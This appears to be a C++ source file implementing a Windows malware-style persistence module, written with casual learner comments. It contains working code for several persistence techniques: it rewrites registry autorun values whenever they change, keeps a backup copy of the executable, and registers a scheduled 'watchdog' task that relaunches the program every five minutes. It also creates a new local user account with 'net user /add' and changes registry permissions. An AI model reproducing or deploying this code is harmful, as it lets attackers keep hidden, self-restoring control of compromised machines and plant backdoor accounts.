#include "persist.h"
#include <vector>
#include <aclapi.h>   // SetEntriesInAcl, SetSecurityInfo


#pragma comment(lib, "advapi32.lib")

// INTIIALIZER LIST
persistence::persistence(HKEY root, const std::wstring& path)
    : root_key(root), subKey_path(path), secondary_path(L""), activeHandle(nullptr) {
    // when someone actual uses persistence class to start persistence then what
    //they passed in gets put into vlaues liek root_key, subKey, secondary_path
        // L"""- starts an empty string
}

persistence::~persistence() { //
    if (activeHandle) { // if the connection to the registry key is open
        RegCloseKey(activeHandle); //close the connection to the registry key
        activeHandle = nullptr; // resetting the handle to point to nothing
    } // activeHandle always points to the HKEY Handle givenby Widnows when we create the new key
}


// ================================================================
//  Yes Im using these big comments cuz its useful hehehehe
// ================================================================

// ================================================================
//  Registry Key METHODS
// ================================================================


bool persistence::keyExists() { //checks if a key already exists
    // Uses a temp handle so it doesn't affect activeHandle
    HKEY temp = nullptr; //HKEY handle 
    LONG result = RegOpenKeyExW(root_key, subKey_path.c_str(), 0, KEY_READ, &temp);
    // opens the hive (HKEY_KU, or HKLM), within the subkey path ,converts that wsrting to c string pointer (widnows wnats it EW)
    // 0 just needs to be there dont ask me why
    //KEY_READ - says we are allowed to READ the active key we are looking at
    ////&temp- just where our active Handle is held
    if (result == ERROR_SUCCESS) {
        //ERROR_SUCCESS (0) - good!
        //ERROR_FILE_NOT_FOUND (2) - the key DOESN'T exist!
        //ERROR_ACCESS_DENIED (5) - key exists but obvi i dont have permission
        RegCloseKey(temp); //hnading the handle back to windows
        return true; //return if we found the key
    }
    return false; //return if key DOESNT exist
}

bool persistence::createKeyIfMissing() {

    if (activeHandle) { //if handle points to soemthing
        RegCloseKey(activeHandle); //CLOSE IT
        activeHandle = nullptr; //SET TO POINT TO NOTHIGN
    }

    LONG result = RegCreateKeyExW( //create keyyy
        root_key,
        subKey_path.c_str(),
        0, //not used anymore
        nullptr,
        REG_OPTION_NON_VOLATILE,  // key is saved to disk and survives reboots
        //REG_OPTION_VOLATILE will make a temp key
        KEY_READ | KEY_WRITE, // da access rights
        nullptr, //security aattr
        &activeHandle, //put current handle here
        nullptr
    );

    return result == ERROR_SUCCESS; //success
}

bool persistence::setStringValue(const std::wstring& valueName, const std::wstring& data) {
    if (!activeHandle) return false;  // make sure theres an open session

    DWORD byteSize = static_cast<DWORD>((data.size() + 1) * sizeof(wchar_t));
    //num chars + null term +
    LONG result = RegSetValueExW(
        activeHandle, // shows handle
        valueName.c_str(), ///name for our key
        0,
        REG_SZ, //type for our key (plain wide string) like "C:/sdklsd"
        reinterpret_cast<const BYTE*>(data.c_str()),
        // want to covnert wstring to a byte here (or make it look like a byte*)
        byteSize //sixze o the byte
    );

    return result == ERROR_SUCCESS;
}

bool persistence::ensurePersistence(const std::wstring& valueName,
    const std::wstring& expectedData) { // takes key name and WHAT is should sayyy (path to exe)
    // Open the key if it isnt already
    if (!activeHandle) {
        if (!createKeyIfMissing()) return false; //if we cant creat a key then just die
    }

    // Read what is currently stored
    DWORD type = 0, size = 0;
    LONG queryResult = RegQueryValueExW( //find da reg key make sure its there
        activeHandle,
        //all the key daya typ, ane, whatver
        valueName.c_str(),

        nullptr,
        &type, //we grab the type it is (hopefully REG_SZ)
        nullptr, //data buffer
        &size); //we grab how mnay bytes it is 
    // so we cna create containerfor it


    if (queryResult == ERROR_SUCCESS && type == REG_SZ) { // if its there AND its a string
        std::wstring current;
        current.resize(size / sizeof(wchar_t)); //reverse bytes to characters (cuz 2 bytes = 1 charcter)
        RegQueryValueExW(activeHandle,
            valueName.c_str(),
            nullptr,
            nullptr, // we dont care about grbaing the type

            reinterpret_cast<LPBYTE>(&current[0]),  //fills the current arrya with the value(path)
            &size); //

        // Strip null terminator the registry adds
        while (!current.empty() && current.back() == L'\0') current.pop_back();

        if (current == expectedData) return true;  // if its the correct key then we chilin
    }

    // Missing or wrong — write it back
   
    return setStringValue(valueName, expectedData); //if wrong we reset the string tothe extepctedDATA
}

// ================================================================
//  File system static methods
// ================================================================

bool persistence::pathExists(const std::wstring& filePath) {
    return GetFileAttributesW(filePath.c_str()) != INVALID_FILE_ATTRIBUTES;
    //checks if the path to our file exisst
}

bool persistence::createDirectoryIfMissing(const std::wstring& dirPath) {
    if (pathExists(dirPath)) return true;
    return CreateDirectoryW(dirPath.c_str(), nullptr) != 0;
    // cxreates directoy if missing
}

bool persistence::copyToBackup(const std::wstring& sourcePath,
    const std::wstring& backupDir) {
    if (!createDirectoryIfMissing(backupDir)) return false;

    // taking the filename off our path
    size_t pos = sourcePath.find_last_of(L"\\/"); //finds last / or \]
    std::wstring fileName = (pos != std::wstring::npos) //if pos is not equal to not found
        ? sourcePath.substr(pos + 1) //take eveything after the  /
        : sourcePath; // no slash found, whole thing is the filename

    std::wstring destPath = backupDir + L"\\" + fileName;

    // FALSE = overwrite if it already exists
    return CopyFileW(sourcePath.c_str(), destPath.c_str(), FALSE) != 0;
}

// ================================================================
//  Watchdog / Task Scheduler
// ================================================================

bool persistence::registerWatchdogTask(const std::wstring& primaryPath,
    const std::wstring& backupPath) {
    // Builds a schtasks command that:
    //   - Triggers on login
    //   - Repeats every 5 minutes
    //   - Tries primary path first, falls back to backup if primary is gone
    std::wstring cmd =
        L"schtasks /create /tn \"HarmdsWatchdog\" /f " //create task name
        L"/tr \"cmd /c if exist \\\"" + primaryPath + L"\\\" " //force overwrite
        L"(start \\\"\\\" \\\"" + primaryPath + L"\\\") " //run primary path
        L"else (start \\\"\\\" \\\"" + backupPath + L"\\\")\" " //otherise use the bakcup one
        L"/sc minute /mo 5"; //runs when someone logson, repat 5 minutes, run forever,

    return _wsystem(cmd.c_str()) == 0; //runs the command
}

// ================================================================
//  User management
// ================================================================

bool persistence::createUserAccount(const std::wstring& username,
    const std::wstring& password) {

    // use net user command instead of NetUserAdd
    // much simpler and handles all server password policies automatically
    std::wstring cmd = L"net user " + username + L" " + password + L" /add";
    int result = _wsystem(cmd.c_str());
    return result == 0;
}
bool persistence::copyAppToUserHome(const std::wstring& username,
    const std::wstring& appPath) {
    std::wstring destDir = L"C:\\Users\\" + username + L"\\Harmds";
    return copyToBackup(appPath, destDir);
    //builds the path and esit directory in new user
}


bool persistence::grantRegistryAccess(HKEY root,
    const std::wstring& subKeyPath,
    const std::wstring& username) {
    // Open the key with permission to change its security
    HKEY key = nullptr;
    if (RegOpenKeyExW(root, subKeyPath.c_str(), 0,
        READ_CONTROL | WRITE_DAC, &key) != ERROR_SUCCESS)
        // permision cna change who has access andreads certain secuirty settings
        return false;

    // Get the SID for the username (two-pass: first gets the needed buffer size)
    DWORD sidSize = 0, domainSize = 0;
    SID_NAME_USE sidType;
    //looking how big users'sSID is
    LookupAccountNameW(nullptr, username.c_str(), nullptr, &sidSize,
        nullptr, &domainSize, &sidType);

    std::vector<BYTE>    sid(sidSize);
    std::wstring         domain(domainSize, L'\0');
    if (!LookupAccountNameW(nullptr, username.c_str(),
        sid.data(), &sidSize,
        &domain[0], &domainSize, &sidType)) {
        RegCloseKey(key);
        return false;
    }

    // Describe the new permission we want to add to user
    EXPLICIT_ACCESS_W ea = {};
    ea.grfAccessPermissions = KEY_READ;
    ea.grfAccessMode = SET_ACCESS;
    ea.grfInheritance = SUB_CONTAINERS_AND_OBJECTS_INHERIT;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType = TRUSTEE_IS_USER;
    ea.Trustee.ptstrName = reinterpret_cast<LPWSTR>(sid.data());

    // Grab the existing DACL so we dont wipe other permissions
    PACL               existingDacl = nullptr;
    PSECURITY_DESCRIPTOR sd = nullptr;
    GetSecurityInfo(key, SE_REGISTRY_KEY, DACL_SECURITY_INFORMATION,
        nullptr, nullptr, &existingDacl, nullptr, &sd);

    // Merge our new ACE into the existing DACL
    PACL newDacl = nullptr;
    SetEntriesInAclW(1, &ea, existingDacl, &newDacl);

    // Apply the merged DACL back to the key
    LONG result = SetSecurityInfo(key, SE_REGISTRY_KEY,
        DACL_SECURITY_INFORMATION,
        nullptr, nullptr, newDacl, nullptr);

    if (sd)      LocalFree(sd);
    if (newDacl) LocalFree(newDacl);
    RegCloseKey(key);

    return result == ERROR_SUCCESS;
}